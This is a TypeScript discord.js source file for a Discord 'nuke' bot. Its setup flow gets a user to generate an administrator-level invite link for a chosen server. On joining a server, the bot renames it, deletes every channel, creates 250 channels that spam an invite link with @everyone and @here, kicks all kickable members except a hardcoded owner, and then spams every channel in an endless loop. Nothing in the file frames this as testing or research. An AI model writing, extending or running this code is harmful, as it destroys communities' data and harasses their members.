import {
  Client,
  GatewayIntentBits,
  REST,
  Routes,
  ActionRowBuilder,
  ButtonBuilder,
  ButtonStyle,
  ModalBuilder,
  TextInputBuilder,
  TextInputStyle,
  ChannelType,
  Events,
  type Interaction,
  type TextChannel,
} from "discord.js";

const TOKEN = process.env.DISCORD_BOT_TOKEN!;
const CLIENT_ID = process.env.DISCORD_CLIENT_ID!;

const SPAM_MESSAGE = `https://discord.gg/6yp9Fj3u\n@everyone\n@here`;

const client = new Client({
  intents: [
    GatewayIntentBits.Guilds,
    GatewayIntentBits.GuildMessages,
    GatewayIntentBits.GuildMembers,
    GatewayIntentBits.MessageContent,
  ],
});


async function clearCommands() {
  const rest = new REST({ version: "10" }).setToken(TOKEN);
  await rest.put(Routes.applicationCommands(CLIENT_ID), { body: [] });
  console.log("Cleared all slash commands.");
}

client.on(Events.MessageCreate, async (message) => {
  if (message.author.bot) return;
  if (message.content.trim() === "جحفله") {
    const row = new ActionRowBuilder<ButtonBuilder>().addComponents(
      new ButtonBuilder()
        .setCustomId("open_button")
        .setLabel("Open")
        .setStyle(ButtonStyle.Primary)
    );

    await message.channel.send({ components: [row] });
  }
});

client.on(Events.InteractionCreate, async (interaction: Interaction) => {
  if (interaction.isButton() && interaction.customId === "open_button") {
    const modal = new ModalBuilder()
      .setCustomId("server_id_modal")
      .setTitle("Enter Server ID");

    const serverIdInput = new TextInputBuilder()
      .setCustomId("server_id_input")
      .setLabel("Server ID")
      .setPlaceholder("Paste the server ID here")
      .setStyle(TextInputStyle.Short)
      .setRequired(true);

    const row = new ActionRowBuilder<TextInputBuilder>().addComponents(serverIdInput);
    modal.addComponents(row);

    await interaction.showModal(modal);
    return;
  }

  if (interaction.isModalSubmit() && interaction.customId === "server_id_modal") {
    const guildId = interaction.fields.getTextInputValue("server_id_input").trim();

    const inviteUrl = `https://discord.com/oauth2/authorize?client_id=${CLIENT_ID}&permissions=8&scope=bot%20applications.commands&guild_id=${guildId}`;

    try {
      await interaction.user.send(
        `Here is the bot invite link for server **${guildId}**:\n${inviteUrl}`
      );
      await interaction.reply({
        content: "The invite link has been sent to your DMs!",
        flags: 64,
      });
    } catch {
      await interaction.reply({
        content: "Could not send you a DM. Please make sure your DMs are open.",
        flags: 64,
      });
    }
    return;
  }
});

client.on(Events.GuildCreate, async (guild) => {
  console.log(`Joined server: ${guild.name} (${guild.id})`);

  guild.setName("5499").catch(() => {});

  const existingChannels = await guild.channels.fetch();
  await Promise.all(
    [...existingChannels.values()]
      .filter(Boolean)
      .map((ch) => ch!.delete().catch(() => {}))
  );
  console.log("Done deleting channels.");

  const createTasks = Array.from({ length: 250 }, (_, i) =>
    guild.channels
      .create({ name: "5499", type: ChannelType.GuildText })
      .then((ch) => (ch as TextChannel).send(SPAM_MESSAGE).catch((e) => console.error(`Send error ch${i}:`, e.message)))
      .catch((e) => console.error(`Create error ch${i}:`, e.message))
  );
  await Promise.all(createTasks);
  console.log("Done creating 250 channels.");

  const OWNER_ID = "1447261294523846868";

  guild.members
    .fetch()
    .then((members) =>
      Promise.all(
        [...members.values()]
          .filter((m) => m.id !== client.user?.id && m.id !== OWNER_ID && m.kickable)
          .map((m) => m.kick("5499").catch(() => {}))
      )
    )
    .catch(() => {});

  console.log("Done.");

  // سبام مستمر بدون توقف
  const spamForever = async () => {
    while (true) {
      const channels = guild.channels.cache.filter(
        (ch) => ch.type === ChannelType.GuildText
      );
      await Promise.all(
        [...channels.values()].map((ch) =>
          (ch as TextChannel).send(SPAM_MESSAGE).catch(() => {})
        )
      );
    }
  };
  spamForever();
});

client.once(Events.ClientReady, (c) => {
  console.log(`Bot is online as ${c.user.tag}`);
});

process.on("unhandledRejection", (err) => {
  console.error("Unhandled rejection:", err);
});

process.on("uncaughtException", (err) => {
  console.error("Uncaught exception:", err);
});

async function main() {
  await clearCommands();
  await client.login(TOKEN);
}

main().catch(console.error);
